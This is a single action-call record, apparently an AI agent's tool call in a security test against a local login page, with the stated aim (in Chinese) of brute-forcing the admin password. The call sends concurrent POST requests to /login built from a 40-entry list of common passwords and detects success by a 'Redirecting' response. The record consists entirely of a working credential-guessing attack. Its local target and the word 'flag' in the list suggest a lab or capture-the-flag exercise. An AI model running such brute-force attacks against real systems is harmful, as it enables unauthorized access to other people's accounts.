# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用常见字典爆破 admin 密码","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":20,"form":{"password":"{{params(pw)}}","username":"admin"},"fuzztag":true,"keyword":"Redirecting","max-body-size":256,"max-requests":40,"method":"POST","redirect-times":0,"url":"http://127.0.0.1:32881/login","variables":{"pw":["admin","admin123","password","123456","12345678","qwerty","root","toor","letmein","admin@123","Admin123","administrator","changeme","router","routerxyz","xyz","abc123","1234","12345","passw0rd","p@ssw0rd","secret","flag","test","guest","default","admin2024","admin2025","123qwe","qwe123","1q2w3e4r","iloveyou","monkey","dragon","master","login","welcome","pass","swordfish","admin888"]}},"identifier":"brute_admin_password"}
```

